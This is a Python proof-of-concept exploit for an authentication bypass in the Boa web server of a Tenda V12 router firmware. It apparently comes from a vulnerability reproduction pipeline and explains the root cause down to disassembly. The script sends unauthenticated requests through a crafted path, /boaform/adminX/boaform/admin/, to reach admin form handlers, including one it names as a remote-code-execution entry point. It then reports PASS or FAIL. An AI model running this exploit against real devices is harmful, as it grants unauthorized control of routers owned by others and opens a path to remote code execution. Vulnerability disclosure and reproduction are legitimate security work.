#!/usr/bin/env python3
"""VULN-v12-misc-authbypass - Tenda V12 V56.1.1.11 Boa auth_authorize boundary bug.

Root cause (vendor /bin/boa, unmodified, MIPS32 BE):
  auth_authorize (0x42122c) matches the request path against the Auth-prefix
  entries built from /home/httpd/boa.conf:
      Auth /              /var/boaSuper.passwd   (pattern "/"     len 1)
      Auth /admin         /var/boaUser.passwd    (pattern "/admin" len 6)
      Auth /boaform/admin /var/boaUser.passwd    (pattern "/boaform/admin" len 14)
  For every entry it does memcmp(path, pattern, len) and then a boundary test:

      004212f4  pattern[len-1] == '/'            -> matched (goto 0x421354)
      0042131c  path[len]      == '/'            -> matched
      00421344  path[len]      == '\\0'          -> matched
      0042134c  b 0x421884                        -> return 1   <-- BUG

  Returning 1 means "authorized" (process_header_end 0x41b5ac: bnez -> continue
  with the request).  So any path that starts with "/boaform/admin" (or "/admin")
  followed by a character that is neither '/' nor NUL skips the whole auth gate.

  The path also has to be dispatched as a script: /boaform/ is a ScriptAlias to
  /web (boa.conf), so a path starting with "/boaform/" gets the request flag
  handled at translate_uri (0xb4 = script) and reaches handleForm (0x42343c).
  handleForm locates the handler name with strstr(path, "/boaform/admin/") and
  matches the remaining suffix against the boaFormDefine() name table.

  Putting it together (no session needed, no cookie, no token):

      GET /boaform/adminX/boaform/admin/formGetInfo HTTP/1.0
        -> alias "/boaform/" matches (prefix)               -> script dispatch
        -> auth entry "/boaform/admin" memcmp OK, path[14]=='X'
           -> boundary test fails -> auth_authorize returns 1 (AUTHORIZED)
        -> handleForm strstr(path, "/boaform/admin/") -> name "formGetInfo"
           -> registered handler runs and answers JSON

  Controls: /boaform/formGetInfo (302 -> /admin/login.asp) and
  /boaform/admin/boaform/admin/formGetInfo (boundary-conforming -> 302).

What this PoC checks (every request carries X-Repro-Nonce):
  1. control: unauthenticated GET /boaform/formGetInfo        -> 302 login
  2. control: unauthenticated GET /boaform/admin/boaform/admin/formGetInfo
              (same path with the boundary honoured)           -> 302 login
  3. control: unauthenticated GET /easySet.html               -> 302 login
  4. trigger: unauthenticated GET /boaform/adminX/boaform/admin/formGetInfo
              -> HTTP 200 + JSON {"lanIp":...} (real handler output)
  5. trigger: unauthenticated GET /boaform/adminX/boaform/admin/easySetupInfo
              -> HTTP 200 + JSON {"onlineLink":...}
  6. trigger: unauthenticated POST /boaform/adminX/boaform/admin/formImportOMCIShell
              (empty body) -> handler's own error page (no 302): the RCE handler
              of the seed CVE-2026-155218 is reachable without authentication
  7. control: /easySet.html is still 302 at the end (we never logged in)

Usage:
    python3 poc/vuln-v12-misc-authbypass.py --target http://127.0.0.1:56828
    REPRO_NONCE=RV-... python3 poc/vuln-v12-misc-authbypass.py --target 127.0.0.1 --port 56828
"""
import argparse
import json
import os
import secrets
import socket
import sys
import traceback

BYPASS = "/boaform/adminX/boaform/admin/"
LOGIN_LOC = "/admin/login.asp"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


_TOKEN = None


def token():
    global _TOKEN
    if _TOKEN is None:
        _TOKEN = nonce() or ("LOCAL-" + secrets.token_hex(8))
    return _TOKEN


class Resp:
    def __init__(self, raw):
        self.raw = raw
        self.status = None
        self.headers = {}
        self.body = raw
        if raw.startswith(b"HTTP/"):
            head, _, body = raw.partition(b"\r\n\r\n")
            self.body = body
            lines = head.split(b"\r\n")
            parts = lines[0].split(b" ")
            if len(parts) >= 2 and parts[1].isdigit():
                self.status = int(parts[1])
            for ln in lines[1:]:
                if b":" in ln:
                    k, v = ln.split(b":", 1)
                    self.headers[k.decode("latin1").strip().lower()] = \
                        v.decode("latin1").strip()

    @property
    def location(self):
        return self.headers.get("location", "")

    def text(self, limit=200):
        return self.body[:limit].decode("latin1", "replace").replace("\n", " ")


def http_raw(host, port, method, path, headers=None, body=b"", timeout=8):
    """One HTTP/1.0 request on a fresh socket, no proxy, X-Repro-Nonce attached."""
    hdrs = {"Host": "%s:%s" % (host, port), "Connection": "close"}
    if nonce():
        hdrs["X-Repro-Nonce"] = nonce()
    for k, v in (headers or {}).items():
        hdrs[k] = v
    if body:
        hdrs["Content-Length"] = str(len(body))
    req = ("%s %s HTTP/1.0\r\n" % (method, path)).encode("latin1")
    for k, v in hdrs.items():
        req += ("%s: %s\r\n" % (k, v)).encode("latin1")
    req += b"\r\n" + body
    with socket.create_connection((host, port), timeout=timeout) as s:
        s.settimeout(timeout)
        s.sendall(req)
        data = b""
        while True:
            try:
                chunk = s.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            data += chunk
    return Resp(data)


def get(host, port, path):
    return http_raw(host, port, "GET", path)


def post(host, port, path, body=b""):
    return http_raw(host, port, "POST", path,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                    body=body)


def is_login_redirect(r):
    return r.status == 302 and LOGIN_LOC in r.location


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if args.target.startswith("http://") or args.target.startswith("https://"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if "/" in rest:
            rest = rest.split("/", 1)[0]
        if ":" in rest:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        else:
            host = rest
    elif port is None and args.target.count(":") == 1:
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if port is None:
        port = 80
    print("target=%s port=%d nonce=%s" % (host, port, nonce() or "<none>"))

    tok = token()
    print("token=%s" % tok)
    checks = Checks()

    # ── 1. control: plain handler URL without a session -> login redirect ──
    r = get(host, port, "/boaform/formGetInfo")
    checks.add("control: unauth GET /boaform/formGetInfo -> 302 login",
               is_login_redirect(r),
               "status=%s location=%s body[:80]=%r" % (r.status, r.location, r.text(80)))

    # ── 2. control: the boundary-conforming twin path is still refused ──
    r = get(host, port, "/boaform/admin/boaform/admin/formGetInfo")
    checks.add("control: unauth GET /boaform/admin/boaform/admin/formGetInfo "
               "(boundary honoured) -> 302 login",
               is_login_redirect(r),
               "status=%s location=%s body[:80]=%r" % (r.status, r.location, r.text(80)))

    # ── 3. control: any protected page is still refused (no session yet) ──
    r = get(host, port, "/easySet.html")
    checks.add("control: unauth GET /easySet.html -> 302 login",
               is_login_redirect(r),
               "status=%s location=%s" % (r.status, r.location))

    # ── 4. trigger: boundary-violating prefix + /boaform/admin/ handler suffix ──
    r = get(host, port, BYPASS + "formGetInfo")
    ok4 = (r.status == 200 and b'"lanIp"' in r.body and b'"lanMask"' in r.body)
    checks.add("trigger: unauth GET " + BYPASS + "formGetInfo -> 200 JSON",
               ok4,
               "status=%s body=%r" % (r.status, r.text(200)))

    # ── 5. trigger: a second handler, different JSON payload ──
    r = get(host, port, BYPASS + "easySetupInfo")
    ok5 = (r.status == 200 and b'"onlineLink"' in r.body and b'"wanMode"' in r.body)
    checks.add("trigger: unauth GET " + BYPASS + "easySetupInfo -> 200 JSON",
               ok5,
               "status=%s body=%r" % (r.status, r.text(200)))

    # ── 6. trigger: the seed CVE-2026-155218 RCE handler is reachable too ──
    #    Empty multipart-less body: the handler answers its own error page
    #    (no HTTP status line, contains "<h4>"), i.e. it was invoked.  It is
    #    NOT a 302 to the login page, so the auth gate was skipped.
    r = post(host, port, BYPASS + "formImportOMCIShell", b"")
    ok6 = (r.status != 302 and b"<h4>" in r.body)
    checks.add("trigger: unauth POST " + BYPASS + "formImportOMCIShell -> "
               "handler error page (not 302)",
               ok6,
               "status=%s body[:160]=%r" % (r.status, r.text(160)))

    # ── 7. control: still unauthenticated after all triggers ──
    r = get(host, port, "/easySet.html")
    checks.add("control: /easySet.html still 302 login after triggers (never logged in)",
               is_login_redirect(r),
               "status=%s location=%s" % (r.status, r.location))

    ok = checks.all_ok
    if args.json:
        print(json.dumps({"checks": checks.items, "token": tok}, ensure_ascii=False, indent=2))
    evidence = (
        "unauth GET /boaform/formGetInfo -> 302 login; unauth GET "
        "/boaform/admin/boaform/admin/formGetInfo -> 302 login; unauth GET "
        "/boaform/adminX/boaform/admin/formGetInfo -> 200 JSON lanIp/lanMask; "
        "unauth GET /boaform/adminX/boaform/admin/easySetupInfo -> 200 JSON; "
        "unauth POST /boaform/adminX/boaform/admin/formImportOMCIShell -> "
        "handler error page (not 302); /easySet.html stays 302 (no login) "
        "token=%s" % tok
    )
    finish("PASS" if ok else "FAIL", evidence)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
